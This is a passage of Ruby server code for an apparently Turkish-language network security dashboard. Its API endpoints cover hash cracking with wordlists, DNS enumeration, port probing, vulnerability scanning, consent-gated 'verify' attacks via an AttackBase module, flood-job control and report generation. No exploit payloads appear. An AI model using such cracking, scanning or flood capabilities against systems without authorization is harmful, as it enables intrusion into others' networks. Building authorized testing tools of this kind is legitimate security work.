        return { status: 'unavailable', reason: 'hash_cracker_unavailable', simulated: false }.to_json
      end
      dir = NetworkAnalyzer::HashCracker::WORDLIST_DIR
      files = Dir.glob(File.join(dir, '*.txt')).first(50).map do |file|
        lines = begin
          File.foreach(file).count
        rescue
          0
        end
        { name: File.basename(file), lines: lines }
      end
      { status: 'ok', dir: dir, wordlists: files, simulated: false,
        note: 'Yalnizca bu dizindeki .txt dosyalari okunur.' }.to_json
    end

    post '/api/hash/crack' do
      content_type :json
      unless defined?(NetworkAnalyzer::HashCracker)
        return { status: 'unavailable', reason: 'hash_cracker_unavailable', simulated: false }.to_json
      end
      body = json_body
      result = NetworkAnalyzer::HashCracker.crack(
        body['hash'],
        words: body['words'],
        wordlist: body['wordlist'],
        rules: body['rules'] != false
      )
      STATE_MUTEX.synchronize do
        STATE[:hash_results] ||= []
        STATE[:hash_results] << result.merge('tested_at' => Time.now.iso8601)
        STATE[:hash_results].shift while STATE[:hash_results].length > 25
      end
      result.to_json
    end

    # ---------------------------------------------------------------
    # Wireless Attack — salt okunur kablosuz tarama.
    # Deauth / handshake / enjeksiyon yok.
    # ---------------------------------------------------------------
    get '/api/wireless/scan' do
      content_type :json
      unless defined?(NetworkAnalyzer::WirelessScan)
        return { status: 'unavailable', reason: 'wireless_scan_unavailable', simulated: false }.to_json
      end
      result = NetworkAnalyzer::WirelessScan.scan
      STATE_MUTEX.synchronize do
        STATE[:wireless_results] = result.merge('tested_at' => Time.now.iso8601)
      end
      result.to_json
    end

    # ---------------------------------------------------------------
    # Lawful Evidence Intake — yalnızca yerel rapor analizi.
    # Telefon numarasından canlı konum sorgusu yoktur; hiçbir operatör
    # veya kolluk sistemine bağlanmaz, ağ isteği atmaz.
    # ---------------------------------------------------------------
    get '/api/lawful/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::LawfulEvidence)
        return { status: 'unavailable', reason: 'lawful_engine_unavailable', simulated: false }.to_json
      end
      begin
        NetworkAnalyzer::LawfulEvidence.status.to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/lawful/analyze' do
      content_type :json
      unless defined?(NetworkAnalyzer::LawfulEvidence)
        return { status: 'unavailable', reason: 'lawful_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::LawfulEvidence.analyze_report(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/lawful/template' do
      content_type :json
      unless defined?(NetworkAnalyzer::LawfulEvidence)
        return { status: 'unavailable', reason: 'lawful_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::LawfulEvidence.request_template(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    post '/api/lawful/chain-of-custody' do
      content_type :json
      unless defined?(NetworkAnalyzer::LawfulEvidence)
        return { status: 'unavailable', reason: 'lawful_engine_unavailable', simulated: false }.to_json
      end
      begin
        body = JSON.parse(request.body.read) rescue {}
        NetworkAnalyzer::LawfulEvidence.chain_of_custody(body).to_json
      rescue => e
        { status: 'error', reason: e.class.to_s, simulated: false, error: safe_text(e.message, 200) }.to_json
      end
    end

    # Traffic — canlı yakalama oturumu yoksa gerçek sayaçları "cached" olarak verir.
    get '/api/traffic/analyze' do
      content_type :json
      proto_stats  = STATE_MUTEX.synchronize { (STATE[:proto_stats] || {}).dup }
      device_usage = STATE_MUTEX.synchronize { (STATE[:device_usage] || {}).dup }
      top_talkers  = device_usage.sort_by { |_, v| -(v[:packets].to_i) }.first(10).map do |ip, v|
        { ip: ip, packets: v[:packets], bytes_in: v[:in], bytes_out: v[:out] }
      end
      {
        source: 'cached_counters', proto_stats: proto_stats, top_talkers: top_talkers,
        timestamp: Time.now.iso8601,
        note: 'Canlı tcpdump/tshark oturumu yok; istatistikler gerçek paket/cihaz sayaçlarından gelir.'
      }.to_json
    end

    # Security Score — gerçek SecurityScorer, mevcut durum girdileriyle çalışır.
    post '/api/security/score' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      results = STATE_MUTEX.synchronize do
        {
          interface: body['interface'].is_a?(Hash) ? body['interface'] : nil,
          network: { hosts: (STATE[:hosts] || {}).dup },
          ports: { open_ports: body['ports'].is_a?(Array) ? body['ports'] : [] },
          vulnerabilities: (STATE[:vulnerabilities] || []).dup,
          dns: body['dns'].is_a?(Hash) ? body['dns'] : {},
          http_tests: body['http_tests'].is_a?(Hash) ? body['http_tests'] : {}
        }
      end
      begin
        scored = NetworkAnalyzer::SecurityScorer.calculate(results)
        score = scored[:overall_score]
        STATE_MUTEX.synchronize do
          STATE[:security_score] = score
          STATE[:risk_score]     = score.nil? ? nil : (100 - score.to_f).round(1)
          STATE[:security_grade] = scored[:grade]
        end
        scored.merge(source: 'security_scorer', timestamp: Time.now.iso8601).to_json
      rescue => e
        { status: 'error', message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
      end
    end

    # Cloud Discovery — gerçek CloudDetector sınıfı.
    get '/api/cloud/discover' do
      content_type :json
      begin
        result = NetworkAnalyzer::CloudDetector.new.detect_environment
        if result.is_a?(Hash) && %w[completed observed].include?(result[:status].to_s)
          record_evidence('cloud', result, source: 'cloud/discover')
        end
        result.to_json
      rescue => e
        { status: 'error', message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
      end
    end

    # Raporlama — gerçek Reporter#render, indirilebilir dosya.
    # Rapor bölümleri ve hazır kapsam şablonları (UI bu listeden üretir)
    get '/api/report/sections' do
      content_type :json
      availability = NetworkAnalyzer::ReportBuilder.availability(report_dataset)
      sections = NetworkAnalyzer::ReportBuilder.section_list.map do |s|
        info = availability[s[:key]] || { count: 0, available: false }
        s.merge(count: info[:count], available: info[:available])
      end
      performed = sections.select { |s| s[:available] }.map { |s| s[:key] }
      {
        sections: sections,
        presets: NetworkAnalyzer::ReportBuilder.preset_list,
        default_preset: 'available',
        performed: performed
      }.to_json
    end

    # ── Baseline / değişiklik takibi ─────────────────────────────────────
    # Yalnızca yerel STATE'i diske yazar; yeni tarama başlatmaz, ağa çıkmaz.
    get '/api/baseline/list' do
      content_type :json
      unless defined?(NetworkAnalyzer::BaselineStore)
        return { status: 'unavailable', error: 'baseline_store_unavailable' }.to_json
      end
      {
        status: 'ok',
        baselines: NetworkAnalyzer::BaselineStore.list,
        max_snapshots: NetworkAnalyzer::BaselineStore::MAX_SNAPSHOTS
      }.to_json
    rescue => e
      { status: 'error', error: 'baseline_list_failed',
        message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/baseline/save' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      unless defined?(NetworkAnalyzer::BaselineStore)
        return { status: 'unavailable', error: 'baseline_store_unavailable' }.to_json
      end
      snapshot = STATE_MUTEX.synchronize do
        NetworkAnalyzer::BaselineStore.snapshot_from(
          STATE, target: body['target'].to_s.strip
        )
      end
      meta = NetworkAnalyzer::BaselineStore.save(
        snapshot, label: body['label'].to_s, note: body['note'].to_s
      )
      { status: 'ok', baseline: meta, counts: snapshot[:counts] }.to_json
    rescue => e
      { status: 'error', error: 'baseline_save_failed',
        message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    post '/api/baseline/diff' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      unless defined?(NetworkAnalyzer::BaselineStore)
        return { status: 'unavailable', error: 'baseline_store_unavailable' }.to_json
      end
      list   = NetworkAnalyzer::BaselineStore.list
      from_id = body['from'].to_s.strip
      to_id   = body['to'].to_s.strip
      from_id = list[1] && list[1][:id].to_s if from_id.empty?
      to_id   = list[0] && list[0][:id].to_s if to_id.empty?

      before = NetworkAnalyzer::BaselineStore.load(from_id)
      after  = NetworkAnalyzer::BaselineStore.load(to_id)
      if before.nil? || after.nil?
        return { status: 'error', error: 'baseline_not_found',
                 hint: 'En az iki baseline kaydı gerekir.' }.to_json
      end

      diff = NetworkAnalyzer::BaselineStore.diff(before, after)
      STATE_MUTEX.synchronize { STATE[:baseline_diff] = diff }
      { status: 'ok', diff: diff }.to_json
    rescue => e
      { status: 'error', error: 'baseline_diff_failed',
        message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
    end

    delete '/api/baseline/:id' do
      content_type :json
      unless defined?(NetworkAnalyzer::BaselineStore)
        return { status: 'unavailable', error: 'baseline_store_unavailable' }.to_json
      end
      deleted = NetworkAnalyzer::BaselineStore.delete(params[:id])
      { status: deleted ? 'ok' : 'error', deleted: deleted }.to_json
    end

    post '/api/report/generate' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      format = %w[terminal json html pdf].include?(body['format'].to_s) ? body['format'].to_s : 'html'
      scope  = body['scope'].to_s.strip
      include_empty = body['include_empty'] == true
      requested = Array(body['sections']).map(&:to_s).uniq & NetworkAnalyzer::ReportBuilder::SECTIONS.keys
      meta = body['meta'].is_a?(Hash) ? body['meta'] : {}
      report_id = SecureRandom.hex(8)

      # Tek veri havuzu: yalnızca STATE'te duran gerçek kayıtlar. Rapor
      # üretimi hiçbir tarama/sorguyu yeniden çalıştırmaz.
      data = report_dataset(report_id: report_id)
      availability = NetworkAnalyzer::ReportBuilder.availability(data)

      if scope == 'available'
        # Otomatik mod: yalnızca gerçek kaydı bulunan bölümler. summary ve
        # methodology üretilmiş bölümlerdir (availability içinde 1 kayıt).
        sections = availability.select { |_k, v| v[:available] }.keys & NetworkAnalyzer::ReportBuilder::SECTIONS.keys
      else
        if requested.empty?
          return {
            status: 'error', reason: 'no_sections_selected',
            message: 'En az bir rapor bölümü seçin veya scope=available ile otomatik mod kullanın.',
            sections: []
          }.to_json
        end
        sections = requested
        # Seçilen ama gerçek kaydı olmayan bölümler aksi istenmedikçe
        # rapora sokulmaz; kullanıcı seçimi boş bölümlerle şişirilmez.
        unless include_empty
          sections = sections.select { |s| availability.dig(s, :available) }
        end
        if sections.empty?
          return {
            status: 'error', reason: 'no_selected_sections_with_data',
            message: 'Seçilen bölümlerin hiçbirinde gerçek kayıt yok. Önce ilgili modülleri çalıştırın veya include_empty=true kullanın.',
            sections: [], requested: requested
          }.to_json
        end
      end
      scope = 'custom' if scope.empty?
      sections = NetworkAnalyzer::ReportBuilder::SECTIONS.keys & sections

      begin
        ext      = format == 'json' ? 'json' : (format == 'terminal' ? 'txt' : (format == 'pdf' ? 'pdf' : 'html'))
        filename = "netanalyzer-#{report_id}.#{ext}"
        path     = File.join(Dir.tmpdir, filename)
        builder = NetworkAnalyzer::ReportBuilder.new(
          data, format: format == 'pdf' ? :html : format.to_sym, sections: sections, scope: scope, meta: meta
        )

        if format == 'pdf'
          unless defined?(NetworkAnalyzer::PdfExporter)
            return { status: 'unavailable', reason: 'pdf_exporter_unavailable', simulated: false }.to_json
          end
          html = builder.render
          result = NetworkAnalyzer::PdfExporter.export(
            html: html, output_path: path, title: meta['title'] || meta[:title]
          )
          unless result[:status] == 'completed'
            return {
              status: result[:status] == 'unavailable' ? 'unavailable' : 'error',
              reason: result[:reason], simulated: false,
              message: result[:note] || result[:error] || 'PDF üretilemedi',
              detail: (result[:tool] || {}).to_s
            }.to_json
          end
        else
          content = builder.render
          File.write(path, content)
        end
        raise 'Rapor dosyası oluşturulamadı' unless File.file?(path)

        STATE_MUTEX.synchronize do
          STATE[:reports] ||= {}
          STATE[:reports][report_id] = {
            id: report_id, format: format, filename: filename, path: path,
            scope: scope, sections: sections, meta: meta,
            generated_at: Time.now.iso8601
          }
        end

        {
          report_id: report_id, status: 'generated', format: format, filename: filename,
          scope: scope, sections: sections,
          download_url: "/api/report/download/#{report_id}",
          summary: builder.summary_line
        }.to_json
      rescue => e
        { status: 'error', message: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200) }.to_json
      end
    end

    get '/api/report/pdf-status' do
      content_type :json
      unless defined?(NetworkAnalyzer::PdfExporter)
        return { status: 'unavailable', reason: 'pdf_exporter_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::PdfExporter.status.to_json
    end

    get '/api/report/download/:id' do
      report_id = params[:id].to_s
      report    = STATE_MUTEX.synchronize { (STATE[:reports] || {})[report_id] }
      content_type :json
      return { error: 'Rapor bulunamadı' }.to_json unless report
      path = report[:path].to_s
      return { error: 'Rapor dosyası bulunamadı' }.to_json unless File.file?(path)
      content_type(report[:format] == 'json' ? 'application/json' : (report[:format] == 'terminal' ? 'text/plain' : (report[:format] == 'pdf' ? 'application/pdf' : 'text/html')))
      headers 'Content-Disposition' => "attachment; filename=\"#{report[:filename]}\""
      File.binread(path)
    end

    # Log yönetimi
    get '/api/logs' do
      content_type :json
      limit  = [[params[:limit].to_i, 1].max, 500].min rescue 100
      events = STATE_MUTEX.synchronize { (STATE[:network_events] || []).last(limit) }
      { logs: events, count: events.length, total: STATE[:network_events]&.length || 0 }.to_json
    end

    delete '/api/logs' do
      content_type :json
      STATE_MUTEX.synchronize { STATE[:network_events] = [] }
      broadcast('logs_cleared', { timestamp: Time.now.to_s })
      { status: 'cleared', timestamp: Time.now.to_s }.to_json
    end

    # Paket export (JSON - pcap yoksa)
    get '/api/packets/export' do
      content_type :json
      packets = STATE_MUTEX.synchronize { STATE[:captured_packets].dup }
      attachment "packets_#{Time.now.strftime('%Y%m%d_%H%M%S')}.json"
      { exported_at: Time.now.to_s, packet_count: packets.length, packets: packets }.to_json
    end

    # DNS enumeration
    post '/api/dns/enum' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      domain = safe_target(body['domain'].to_s.strip)
      return { status: 'error', error: 'invalid_domain', simulated: false }.to_json unless domain

      if defined?(NetworkAnalyzer::AuthzScope)
        allowed, scope_info = NetworkAnalyzer::AuthzScope.authorized?(domain, 'scan')
        unless allowed
          return { status: 'error', error: 'target_out_of_scope', domain: domain,
                   detail: scope_info.to_s, simulated: false }.to_json
        end
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'dns_enumeration', target: domain, result: { record_types: %w[A MX NS TXT] }
        )
      end

      results = { domain: domain, records: {}, status: 'completed', simulated: false, timestamp: Time.now.to_s }
      resolver = Resolv::DNS.new
      begin
        results[:records][:A]   = resolver.getresources(domain, Resolv::DNS::Resource::IN::A).map { |r| r.address.to_s }
      rescue; results[:records][:A] = []; end
      begin
        results[:records][:MX]  = resolver.getresources(domain, Resolv::DNS::Resource::IN::MX).map { |r| { pref: r.preference, exchange: r.exchange.to_s } }
      rescue; results[:records][:MX] = []; end
      begin
        results[:records][:NS]  = resolver.getresources(domain, Resolv::DNS::Resource::IN::NS).map { |r| r.name.to_s }
      rescue; results[:records][:NS] = []; end
      begin
        results[:records][:TXT] = resolver.getresources(domain, Resolv::DNS::Resource::IN::TXT).map { |r| r.strings.join(' ') }
      rescue; results[:records][:TXT] = []; end
      resolver.close rescue nil
      results.to_json
    rescue => e
      { error: e.message }.to_json
    end

    # MAC / OUI Lookup
    get '/api/oui/lookup/:mac' do
      content_type :json
      mac = params[:mac].to_s.upcase.gsub(/[^0-9A-F]/, '')
      return { error: 'Invalid MAC' }.to_json if mac.length < 6

      oui = mac[0..5]
      vendor = nil
      if defined?(NetworkAnalyzer::OUILookup)
        begin
          vendor = NetworkAnalyzer::OUILookup.lookup(oui)
        rescue; end
      end
      { mac: params[:mac], oui: oui, vendor: vendor || 'Unknown' }.to_json
    end

    # External connection test
    post '/api/connection/external' do
      content_type :json
      gateway = STATE_MUTEX.synchronize { STATE[:gateway] }
      targets = []

      if gateway && defined?(NetworkAnalyzer::AuthzScope)
        allowed, = NetworkAnalyzer::AuthzScope.authorized?(gateway, 'scan')
        targets << { host: gateway, label: 'Yerel ağ geçidi' } if allowed
      end

      if defined?(NetworkAnalyzer::AuthzScope)
        scope = NetworkAnalyzer::AuthzScope.load_scope
        Array(scope[:targets]).first(3).each do |t|
          next unless safe_target(t)
          allowed, = NetworkAnalyzer::AuthzScope.authorized?(t, 'scan')
          targets << { host: t, label: 'Yetkili hedef' } if allowed
        end
      end

      targets.uniq! { |t| t[:host] }
      if targets.empty?
        return { internet: false, targets: [], status: 'unavailable',
                 reason: 'no_authorized_target', simulated: false,
                 note: 'Kapsamda yetkili hedef yok; harici bağlantı testi yapılmadı.' }.to_json
      end

      results = targets.map do |t|
        t0      = Time.now
        ok      = NetworkAnalyzer::DashboardServer.ping_host(t[:host], 2)
        latency = ((Time.now - t0) * 1000).round(1)
        { host: t[:host], label: t[:label], reachable: ok, latency_ms: ok ? latency : nil }
      end
      internet_ok = results.any? { |r| r[:reachable] }
      { internet: internet_ok, targets: results, status: 'completed',
        simulated: false, timestamp: Time.now.to_s }.to_json
    end

    # Yabancı cihaz tespiti
    get '/api/devices/unknown' do
      content_type :json
      hosts = STATE_MUTEX.synchronize { STATE[:hosts].dup }
      unknown = hosts.values.select do |h|
        h[:hostname].nil? && (h[:vendor].nil? || h[:vendor] == 'Unknown' || h[:vendor].to_s.include?('Randomized'))
      end
      unknown = unknown.map { |h| NetworkAnalyzer::DashboardServer.enrich_device(h) }
      { unknown_devices: unknown, count: unknown.length, timestamp: Time.now.to_s }.to_json
    end

    # ==========================================
    # JS UYUMLU ALIAS & EKSİK ENDPOINT'LER
    # app.js'nin çağırdığı tüm endpoint'ler
    # ==========================================

    # /api/metrics - dashboard header için
    get '/api/metrics' do
      content_type :json
      STATE_MUTEX.synchronize do
        active_scans = STATE[:active_scans] || {}
        alerts       = STATE[:alerts] || []
        ev = STATE[:evaluation] || {}
        ev_sources = ev[:sources].is_a?(Hash) ? ev[:sources] : {}
        evaluated = ev[:completed] == true && ev_sources.any?
        threat = STATE[:threat_score] || 0
        security = evaluated ? (100 - threat) : nil
        ctx = STATE[:score_context].is_a?(Hash) ? STATE[:score_context] : {}
        summary = ctx[:summary].is_a?(Hash) ? ctx[:summary] : {}
        numeric_grade = if evaluated
                          if defined?(NetworkAnalyzer::MonitorScore)
                            NetworkAnalyzer::MonitorScore.numeric_grade_for(security)
                          else
                            security >= 90 ? 'A' : security >= 75 ? 'B' : security >= 60 ? 'C' : security >= 40 ? 'D' : 'F'
                          end
                        end
        grade = evaluated ? (summary[:grade] || numeric_grade) : nil
        score_source = evaluated ? ctx[:source] : nil
        score_at = evaluated ? ctx[:at] : nil
        if evaluated && (score_source.to_s.empty? || score_at.to_s.empty?)
          latest_source, latest_at = ev_sources.max_by { |_k, v| v.to_s }
          score_source = latest_source.to_s if score_source.to_s.empty?
          score_at = latest_at if score_at.to_s.empty?
        end
        {
          packets_total: STATE[:packets_total] || 0,
          devices:       (STATE[:hosts] || {}).length,
          alerts:        alerts.length,
          active_tasks:  active_scans.length,
          foreign:       (STATE[:hosts] || {}).values.count { |h| h[:mac].nil? || h[:hostname].nil? },
          threat_score:  evaluated ? threat : nil,
          security_score: security,
          evaluated:     evaluated,
          grade:         grade,
          numeric_grade: evaluated ? numeric_grade : nil,
          grade_cap:     evaluated ? summary[:grade_cap] : nil,
          grade_cap_reason: evaluated ? summary[:grade_cap_reason] : nil,
          confirmed_count: evaluated ? summary[:confirmed_count] : nil,
          potential_count: evaluated ? summary[:potential_count] : nil,
          score_source:  evaluated ? score_source : nil,
          score_at:      evaluated ? score_at : nil,
          score_target:  evaluated ? ctx[:target] : nil,
          cve_source:    evaluated ? summary[:cve_source] : nil,
          cve_warning_code: evaluated ? summary[:cve_warning_code] : nil,
          cve_warning:   evaluated ? summary[:cve_warning] : nil,
          evaluation_sources: ev_sources,
          last_scan_at:  ev[:last_scan_at],
          uptime_sec:    (Time.now - Time.parse(STATE[:uptime_start].to_s)).to_i
        }.to_json
      end
    rescue
      { packets_total: 0, devices: 0, alerts: 0, active_tasks: 0, foreign: 0,
        threat_score: nil, evaluated: false, security_score: nil, evaluation_sources: {}, uptime_sec: 0,
        grade: nil, numeric_grade: nil, grade_cap: nil, grade_cap_reason: nil,
        confirmed_count: nil, potential_count: nil, score_source: nil, score_at: nil, score_target: nil,
        cve_source: nil, cve_warning_code: nil, cve_warning: nil }.to_json
    end

    # /api/network — mevcut ağ bilgisi (GET)
    get '/api/network' do
      content_type :json
      net = STATE_MUTEX.synchronize { STATE[:current_network] }
      (net || {}).to_json
    end

    # /api/network/discover — ağ keşfini başlat (POST)
    post '/api/network/discover' do
      content_type :json
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'network_discover', started: Time.now.to_f }
      end
      Thread.new do
        begin
          network = NetworkAnalyzer::DashboardServer.discover_current_network
          if network
            devices = NetworkAnalyzer::DashboardServer.scan_network_devices(network)
            STATE_MUTEX.synchronize do
              STATE[:current_network]  = network
              STATE[:interface]        = network[:interface]
              STATE[:gateway]          = network[:gateway]
              STATE[:discovered_ips]   = devices.map { |d| d[:ip] }
              devices.each { |d| STATE[:hosts][d[:ip]] = d }
            end
            NetworkAnalyzer::DashboardServer.broadcast('network_discovered', network)
            NetworkAnalyzer::DashboardServer.broadcast('devices_updated', { devices: devices })
          end
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'network', message: "Discovery error: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/devices/:ip/details — tek cihazın sahip/MAC/vendor bilgisi
    get '/api/devices/:ip/details' do
      content_type :json
      ip = params[:ip]
      net = STATE_MUTEX.synchronize { STATE[:current_network] }
      dev = STATE_MUTEX.synchronize { STATE[:hosts][ip] }

      unless dev
        arp_map = NetworkAnalyzer::DashboardServer.arp_entries_for(net || { ip: ip })
        arp_map = {} unless arp_map.is_a?(Hash)
        dev = {
          ip: ip,
          mac: arp_map[ip],
          type: arp_map[ip] ? 'arp_discovered' : 'unknown',
          status: arp_map[ip] ? 'active' : 'unknown',
          last_seen: Time.now.to_s
        }
      end

      dev = NetworkAnalyzer::DashboardServer.enrich_device(dev)
      dev[:is_gateway] = !!(net && net[:gateway] == ip)
      dev[:is_self]    = !!(net && net[:ip] == ip)

      ports = []
      common = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995, 1433, 3306, 3389, 8080]
      mutex = Mutex.new
      threads = common.map do |port|
        Thread.new(port) do |p|
          begin
            Socket.tcp(ip, p, connect_timeout: 0.35) { |sock| sock.close }
            mutex.synchronize { ports << p }
          rescue
            nil
          end
        end
      end
      threads.each(&:join)

      { device: dev, open_ports: ports.sort }.to_json
    end

    # /api/devices — cihaz listesi (GET)
    get '/api/devices' do
      content_type :json
      devices = STATE_MUTEX.synchronize { STATE[:hosts].values }
      devices.map { |d| d[:vendor] && d[:device_type] ? d : NetworkAnalyzer::DashboardServer.enrich_device(d) }.to_json
    end

    # /api/tasks — aktif görevler (GET)
    get '/api/tasks' do
      content_type :json
      active = STATE_MUTEX.synchronize do
        (STATE[:active_scans] || {}).map { |id, info| { id: id }.merge(info) }
      end
      { active: active, count: active.length }.to_json
    end

    # /api/tasks/:id — görevi durdur (DELETE)
    delete '/api/tasks/:id' do
      content_type :json
      task_id = params[:id].to_s
      flood_entry = FLOOD_JOBS_MUTEX.synchronize { FLOOD_JOBS[task_id] }
      if flood_entry
        result = NetworkAnalyzer::DashboardServer.stop_flood_job(task_id)
        if result[:status] == 'stopped'
          NetworkAnalyzer::DashboardServer.broadcast('task_stopped', {
            task_id: task_id, status: result[:status], count: result[:count],
            remaining: result[:remaining], elapsed_sec: result[:elapsed_sec]
          })
        end
        return result.to_json
      end
      ok = STATE_MUTEX.synchronize do
        entry = STATE[:active_scans][task_id] ||
                STATE[:flood_tests][task_id] ||
                STATE[:exploit_tests][task_id] ||
                STATE[:stress_results][task_id] ||
                STATE[:portscan_results][task_id] ||
                STATE[:nessus_tasks][task_id] ||
                STATE[:asset_tasks][task_id] ||
                STATE[:compliance_tasks][task_id]
        if entry
          entry[:cancel] = true
          entry[:status] = 'cancelled'
          true
        else
          false
        end
      end
      NetworkAnalyzer::DashboardServer.broadcast('task_stopped', { task_id: task_id }) if ok
      { status: ok ? 'stopped' : 'not_found', task_id: task_id }.to_json
    end

    # /api/alerts — uyarı listesi (GET)
    get '/api/alerts' do
      content_type :json
      alerts = STATE_MUTEX.synchronize { STATE[:alerts] || [] }
      { alerts: alerts, count: alerts.length }.to_json
    end

    # /api/alerts — uyarıları temizle (DELETE)
    delete '/api/alerts' do
      content_type :json
      STATE_MUTEX.synchronize { STATE[:alerts] = [] }
      NetworkAnalyzer::DashboardServer.broadcast('alerts_cleared', {})
      { status: 'cleared' }.to_json
    end

    # /api/vuln — zafiyet taraması (POST)
    post '/api/vuln' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      profile = body['profile'].to_s.empty? ? 'standard' : body['profile'].to_s
      ports   = body['ports'].to_s.strip.empty? ? profile : body['ports'].to_s.strip
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = {
          status: 'running', tool: 'vuln', target: target,
          profile: profile, ports: ports, started: Time.now.to_f
        }
      end
      Thread.new do
        begin
          results = NetworkAnalyzer::DashboardServer.scan_vulnerabilities(target, ports, task_id)
          if NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
            NetworkAnalyzer::DashboardServer.broadcast('vuln_cancelled', { task_id: task_id, target: target })
          else
            NetworkAnalyzer::DashboardServer.broadcast('vuln_scan_complete', results)
            NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'vulnerability_scanner', message: "#{target}: #{results[:vulnerabilities].length} zafiyet bulundu", type: 'info' })
          end
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'vulnerability_scanner', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started', profile: profile, ports: ports }.to_json
    end

    get '/api/vuln/status/:task_id' do
      content_type :json
      id = params[:task_id]
      result = STATE_MUTEX.synchronize { STATE[:vuln_results][id] }
      if result
        result.to_json
      else
        st = STATE_MUTEX.synchronize { STATE[:active_scans][id] }
        st ? { task_id: id, status: st[:status] || 'running', target: st[:target], progress: st[:progress] || 0, stage: st[:stage] }.to_json : { error: 'Scan not found' }.to_json
      end
    end

    # Vuln aktif doğrulama: AttackBase'in zararsız adımları yeniden kullanılır.
    # Yalnızca gerçek yanıtla tamamlanan adımlar `confidence: confirmed` bulgu
    # olarak STATE[:vuln_verifications] içine yazılır; ret/hata bulgu olmaz.
    get '/api/vuln/verifications' do
      content_type :json
      rows = STATE_MUTEX.synchronize { Array(STATE[:vuln_verifications]).last(50).dup }
      {
        status: 'ok',
        allowed_actions: defined?(NetworkAnalyzer::DashboardServer::VULN_VERIFY_ACTIONS) ?
          NetworkAnalyzer::DashboardServer::VULN_VERIFY_ACTIONS : [],
        count: rows.length,
        verifications: rows,
        simulated: false,
        note: 'Yalnızca AttackBase üzerinden gerçek yanıtla tamamlanan doğrulamalar confidence=confirmed olarak listelenir.'
      }.to_json
    end

    post '/api/vuln/verify' do
      content_type :json
      unless defined?(NetworkAnalyzer::AttackBase)
        return { status: 'unavailable', reason: 'attack_base_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      action = body['action'].to_s.strip
      allowed_actions = NetworkAnalyzer::DashboardServer::VULN_VERIFY_ACTIONS
      unless allowed_actions.include?(action)
        return { status: 'error', reason: 'unsupported_vuln_verify_action', action: action,
                 allowed_actions: allowed_actions, simulated: false }.to_json
      end
      target = body['target'].to_s.strip
      if defined?(NetworkAnalyzer::AuthzScope)
        scope_ok, scope_info = NetworkAnalyzer::AuthzScope.authorized?(target, 'vuln')
        unless scope_ok
          begin
            NetworkAnalyzer::AuthzScope.audit_action(
              action: 'vuln_verify', target: target,
              result: { attack_action: action, status: 'denied', reason: 'target_out_of_scope' }
            )
          rescue StandardError
            nil
          end
          return { status: 'denied', reason: 'target_out_of_scope', authorized: false,
                   target: target, action: action, detail: scope_info, simulated: false,
                   confidence: 'none' }.to_json
        end
      end
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, required_action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, required_action || 'vuln')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      result = NetworkAnalyzer::AttackBase.run(
        action: action,
        target: target,
        consent: body['consent'],
        authorized: body['authorized'],
        params: body['params'].is_a?(Hash) ? body['params'] : {},
        scope_check: scope_check,
        audit: audit
      )
      if result[:status] == 'completed' &&
         defined?(NetworkAnalyzer::EvidenceStore) &&
         NetworkAnalyzer::EvidenceStore.recordable_result?(result)
        findings = NetworkAnalyzer::DashboardServer.build_vuln_verification_findings(result)
        verify_params = if result[:params].is_a?(Hash)
                          result[:params]
                        elsif body['params'].is_a?(Hash)
                          body['params']
                        else
                          {}
                        end
        record = {
          id: SecureRandom.hex(8),
          action: result[:action] || action,
          action_name: result[:action_name] || action,
          target: result[:target] || target,
          status: 'completed',
          confidence: 'confirmed',
          verification: 'attack_base',
          source: 'attack_base',
          parameters: verify_params.merge(action: result[:action] || action),
          findings: findings,
          result: result,
          evidence_quality: result[:evidence_quality],
          manual_verification_required: result[:manual_verification_required],
